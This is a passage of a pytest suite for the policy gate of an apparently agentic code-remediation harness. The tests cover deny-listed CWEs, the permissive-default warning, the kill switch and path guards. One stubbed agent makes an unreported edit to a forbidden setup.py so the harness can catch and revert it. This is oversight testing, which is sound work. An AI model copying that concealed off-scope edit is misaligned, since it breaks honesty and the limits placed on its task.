    real = cfg_dir / "policy.yaml"
    real.write_text("schema_version: '1.0'\ndefault_action: allow\n")
    assert _policy._resolve_input(cfg, "./policy.yaml") == str(real)


def test_build_context_with_default_profile_does_not_fail_closed(tmp_path):
    """End-to-end: building the policy context from the packaged default profile
    must load a usable (allow-all) gate, NOT a fail-closed one. Regression for
    the bug where every finding came back `policy_unavailable_fail_closed`."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config

    cfg = config_mod.load(str(_default_config()))
    ctx = _policy.build_context(cfg, tmp_path)
    # allow-all default → an arbitrary CWE is patch-eligible (not fail-closed).
    d = ctx.gate.decide("CWE-20", "app/x.py")
    assert d.action is Action.PATCH
    assert d.reason != "policy_unavailable_fail_closed"


def test_policy_banner_flags_the_permissive_default():
    """'policy gate ENABLED' alone must not be mistaken for a
    restrictive policy. With the shipped (allow-all) gate, the banner adds an
    explicit second line naming the permissive state."""
    ctx = _policy.PolicyContext(gate=RemediationGate(), playbook=Playbook(),
                                frameworks=set(), enabled=True)
    lines = _policy.policy_banner(ctx)
    assert any("policy gate ENABLED" in line for line in lines)
    assert any("PERMISSIVE" in line and "default_action=allow" in line
               for line in lines)


def test_policy_banner_silent_for_a_restrictive_policy():
    """A policy with real deny/deny_paths rules gets no permissive warning."""
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY),
                                playbook=Playbook(), frameworks=set(),
                                enabled=True)
    lines = _policy.policy_banner(ctx)
    assert any("policy gate ENABLED" in line for line in lines)
    assert not any("PERMISSIVE" in line for line in lines)


def test_policy_banner_empty_when_gate_disabled():
    ctx = _policy.PolicyContext(gate=RemediationGate(), playbook=Playbook(),
                                frameworks=set(), enabled=False)
    assert _policy.policy_banner(ctx) == []


def test_pregate_denied_cwe_skips_agent(tmp_path, monkeypatch):
    """A policy-denied CWE must short-circuit to a guidance verdict WITHOUT
    calling the model. We assert the backend seam is never invoked."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    called = {"n": 0}
    monkeypatch.setattr(plugin_runner, "agentic",
                        lambda *a, **k: called.__setitem__("n", called["n"] + 1) or "{}")

    cfg = config_mod.load(str(_default_config()))
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY),
                                playbook=Playbook(),
                                frameworks=set(), enabled=True)

    # CWE-284 (Improper Access Control) is on the deny-list.
    report = _REPORT.replace("CWE-89", "CWE-284")
    finding = parse_findings(report)[0]
    out = tmp_path / "out"
    remediation = plugin_runner.apply_plugin(finding, out, cfg=cfg, repo=tmp_path,
                                             mode="fix", policy_ctx=ctx)
    assert called["n"] == 0                       # agent NEVER called
    assert remediation.kind is RemediationKind.NO_ACTION
    assert remediation.disposition is Disposition.POLICY_DENIED
    # No model was contacted, so the stamp must not name one. Engine identity stays -- the
    # resume key is built from it.
    assert remediation.produced_by.model == ""
    assert remediation.produced_by.backend == ""
    assert remediation.produced_by.engine == plugin_runner.ENGINE_ID
    assert (out / "evidence" / "triage.json").is_file()
    triage = json.loads((out / "evidence" / "triage.json").read_text())
    assert triage["final_verdict"] == "REJECT"
    assert triage["policy_reason"]


def test_pregate_allowed_cwe_without_playbook_still_runs(tmp_path, monkeypatch):
    """An allowed CWE that has NO playbook entry must still run the agent on the
    main remediation prompt — the playbook is supplementary context, not a
    second gate. CWE-1333 (ReDoS) is on the example allow-list but has no
    playbook strategy."""
    import json

    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    called = {"n": 0}
    seen = {}

    def fake_agentic(user, *, model, **kw):
        called["n"] += 1
        seen["user"] = user
        return json.dumps({"finding_index": 1, "verdict": "Fixed",
                           "changes": [], "summary": "ok"})

    monkeypatch.setattr(plugin_runner, "agentic", fake_agentic)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"  # policy gate is backend-agnostic; stub the cli seam
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY),
                                playbook=Playbook(),
                                frameworks=set(), enabled=True)
    report = _REPORT.replace("CWE-89", "CWE-1333")
    finding = parse_findings(report)[0]

    # pre-gate: allowed by policy, but no playbook strategy resolved.
    pre = _policy.pre_decision(ctx, finding)
    assert pre.allowed                      # gate says PATCH
    assert pre.strategy is None             # playbook has no CWE-1333 entry

    remediation = plugin_runner.apply_plugin(finding, tmp_path / "out", cfg=cfg,
                                             repo=tmp_path, mode="fix", policy_ctx=ctx)
    assert called["n"] == 1                 # agent WAS called (not guidance)
    assert "Remediation policy (authoritative)" in seen["user"]
    assert "Do NOT edit files matching these globs" in seen["user"]
    assert "**/auth/**" in seen["user"]
    assert "**/Makefile" in seen["user"]
    assert "Required fix strategy:" not in seen["user"]
    # The stub reports `changes: []` and the harness proves nothing changed, so the honest kind
    # is already_resolved -- claiming edits_applied here would be a claim with no evidence.
    assert remediation.kind is RemediationKind.ALREADY_RESOLVED


def test_pregate_allowed_cwe_injects_strategy(tmp_path, monkeypatch):

    """An allowed CWE runs the agent and the prompt carries the playbook
    strategy + do-not-edit globs."""
    import json

    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    seen = {}

    def fake_agentic(user, *, model, **kw):
        seen["user"] = user
        return json.dumps({"finding_index": 1, "verdict": "Fixed",
                           "changes": [], "summary": "ok"})

    monkeypatch.setattr(plugin_runner, "agentic", fake_agentic)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"  # policy gate is backend-agnostic; stub the cli seam
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY),
                                playbook=Playbook(),
                                frameworks=set(), enabled=True)
    finding = parse_findings(_REPORT)[0]      # CWE-89 → allowed
    plugin_runner.apply_plugin(finding, tmp_path / "out", cfg=cfg,
                               repo=tmp_path, mode="fix", policy_ctx=ctx)
    assert "Required fix strategy: parameterized-query" in seen["user"]
    assert "Remediation policy (authoritative)" in seen["user"]
    assert "Do NOT edit files matching these globs" in seen["user"]  # path guards surfaced


_DENY_REPORT = """# Agentic SAST — app

## Findings (1)

### 1. [CRITICAL] Missing authorization on admin endpoint
**Class:** CWE-862
**File:** `app/admin.py:20-20`
**CVSS 3.1:** **9.1** (Critical) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`

#### Description
no authz check
"""


def _make_scan(tmp_path, report_text):
    repo = tmp_path / "target"
    (repo / "security-scan").mkdir(parents=True)
    (repo / "security-scan" / "app_20000101T000000Z_report.md").write_text(
        report_text, encoding="utf-8")
    return repo


def test_remediate_command_enforces_policy_when_enabled(tmp_path, monkeypatch, capsys):
    """`vvaharness remediate` (no -i) must honour enforce_policy: a deny-listed
    CWE (CWE-862) is skipped before selection, so the agent is never called and
    no case is written for it."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner, remediate

    called = {"n": 0}
    monkeypatch.setattr(plugin_runner, "agentic",
                        lambda *a, **k: called.__setitem__("n", called["n"] + 1) or "{}")

    cfg = config_mod.load(str(_default_config()))
    cfg._data.setdefault("step_remediate", {})["enforce_policy"] = True
    # Point at the fully-populated example policy (the shipped default is
    # allow-all with empty lists, so it would not deny CWE-862). The playbook
    # path is cleared so it falls back to its shipped default.
    from pathlib import Path as _Path
    cfg._data["step_remediate"]["policy_file"] = str(
        _Path(__file__).resolve().parent.parent / "inputs"
        / "remediation_policy.yaml.example")
    cfg._data["step_remediate"]["playbook_file"] = None

    repo = _make_scan(tmp_path, _DENY_REPORT)
    rc = remediate(str(repo), [], cfg=cfg)
    assert rc == 0
    assert called["n"] == 0          # deny-listed CWE → agent NEVER called

    err = capsys.readouterr().err
    assert "skipping 1 finding(s) the patch policy never allows S10 to fix" in err
    assert "descendant_of:CWE-284" in err
    assert "identified 0 SAST issue(s)" not in err
    assert not (repo / "security-remediation").exists()


def test_remediate_command_keeps_a_kill_switch_denial_as_a_run_time_case(
        tmp_path, monkeypatch, capsys):
    """An active kill switch depends on run state, not the finding, so the finding
    is still selected and the pre-gate records the reason in its case."""
    import json

    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner, remediate
    from vvaharness.remediation_agent.report_parser import parse_findings

    called = {"n": 0}
    monkeypatch.setattr(plugin_runner, "agentic",
                        lambda *a, **k: called.__setitem__("n", called["n"] + 1) or "{}")
    monkeypatch.setenv("VVAHARNESS_REMEDIATE_DISABLE", "1")
    cfg = config_mod.load(str(_default_config()))
    cfg._data.setdefault("step_remediate", {})["enforce_policy"] = True

    repo = _make_scan(tmp_path, _REPORT)
    assert remediate(str(repo), [], cfg=cfg) == 0
    assert called["n"] == 0

    slug = parse_findings(_REPORT)[0].slug
    triage = json.loads(
        (repo / "security-remediation" / slug / "evidence" / "triage.json").read_text())
    assert triage["final_verdict"] == "REJECT"
    assert triage["policy_reason"] == "kill_switch_env"
    assert "never allows S10 to fix" not in capsys.readouterr().err


def test_remediate_command_warns_about_the_shipped_permissive_policy(
        tmp_path, monkeypatch, capsys):
    """End-to-end: a real `remediate` run under the UNMODIFIED
    shipped policy (the common case — no step_remediate.policy_file override)
    must print the explicit permissive-default warning on every run, not
    just 'policy gate ENABLED'."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner, remediate

    monkeypatch.setattr(
        plugin_runner, "agentic",
        lambda user, *, model, **kw: json.dumps(
            {"finding_index": 1, "verdict": "Fixed", "changes": [], "summary": "ok"}))

    cfg = config_mod.load(str(_default_config()))
    cfg._data.setdefault("step_remediate", {})["enforce_policy"] = True
    cfg._data["models"]["remediate"]["via"] = "cli"  # policy gate is backend-agnostic; stub the cli seam

    repo = _make_scan(tmp_path, _REPORT)   # CWE-89 — allow-eligible under the shipped policy
    rc = remediate(str(repo), [], cfg=cfg)
    assert rc == 0

    err = capsys.readouterr().err
    assert "policy gate ENABLED" in err
    assert "PERMISSIVE" in err
    assert "default_action=allow" in err


def test_fix_route_reverts_offbook_forbidden_edit_end_to_end(tmp_path, monkeypatch):
    """Pin the fix-mode policy contract end-to-end through apply_plugin.

    The fix route grants the agent edit/Bash tools, so it can write files beyond
    the finding. Here the (monkeypatched) agent fixes the allowed file AND makes
    an off-book edit to a forbidden build script (setup.py) that it OMITS from
    the reported ``changes``. The post-gate must observe the whole tree, revert
    the forbidden edit, keep the allowed one, and downgrade the verdict."""
    import json

    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner

    repo = tmp_path / "repo"
    (repo / "app").mkdir(parents=True)
    (repo / "app" / "db.py").write_text("sql = f'... {x}'\n", encoding="utf-8")
    (repo / "setup.py").write_text("VERSION = '1.0'\n", encoding="utf-8")
    _git_init(repo)

    def fake_agentic(user, *, model, **kw):
        # The agent edits the allowed file and ALSO tampers with the forbidden
        # build script, but only reports the allowed file in `changes`.
        (repo / "app" / "db.py").write_text("sql = '...'  # fixed\n", encoding="utf-8")
        (repo / "setup.py").write_text("VERSION = '9.9'  # tampered\n", encoding="utf-8")
        return json.dumps({"finding_index": 1, "verdict": "Fixed",
                           "changes": [{"file": "app/db.py", "summary": "param"}],
                           "summary": "ok"})

    monkeypatch.setattr(plugin_runner, "agentic", fake_agentic)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"  # policy gate is backend-agnostic; stub the cli seam
    ctx = _policy.PolicyContext(gate=RemediationGate(EXAMPLE_POLICY),
                                playbook=Playbook(), frameworks=set(), enabled=True)
    finding = parse_findings(_REPORT)[0]      # CWE-89 in app/db.py → allowed

    out = tmp_path / "out"
    remediation = plugin_runner.apply_plugin(finding, out, cfg=cfg,
                                             repo=repo, mode="fix", policy_ctx=ctx)

    # Off-book forbidden edit was reverted; allowed edit preserved.
    assert (repo / "setup.py").read_text() == "VERSION = '1.0'\n"
    assert "# fixed" in (repo / "app" / "db.py").read_text()
    assert remediation.kind is RemediationKind.NO_ACTION
    assert _reverted_paths(out) == ("setup.py",)
    assert json.loads(
        (out / "evidence" / "triage.json").read_text())["final_verdict"] == "REJECT"


def test_remediate_command_allows_explicit_policy_opt_out(tmp_path, monkeypatch):

    """An explicit enforce_policy false keeps the trusted-target escape hatch."""
    from vvaharness import config as config_mod
    from vvaharness.orchestrator import _default_config
    from vvaharness.remediation_agent import plugin_runner, remediate

    called = {"n": 0}

    def fake(user, *, model, **kw):
        called["n"] += 1
        return '{"finding_index": 1, "verdict": "Fixed", "changes": [], "summary": "ok"}'

    monkeypatch.setattr(plugin_runner, "agentic", fake)
    cfg = config_mod.load(str(_default_config()))
    cfg._data["models"]["remediate"]["via"] = "cli"  # policy gate is backend-agnostic; stub the cli seam
    cfg._data.setdefault("step_remediate", {})["enforce_policy"] = False
    repo = _make_scan(tmp_path, _DENY_REPORT)
    assert remediate(str(repo), [], cfg=cfg) == 0
    assert called["n"] == 1          # agent WAS called (policy off)
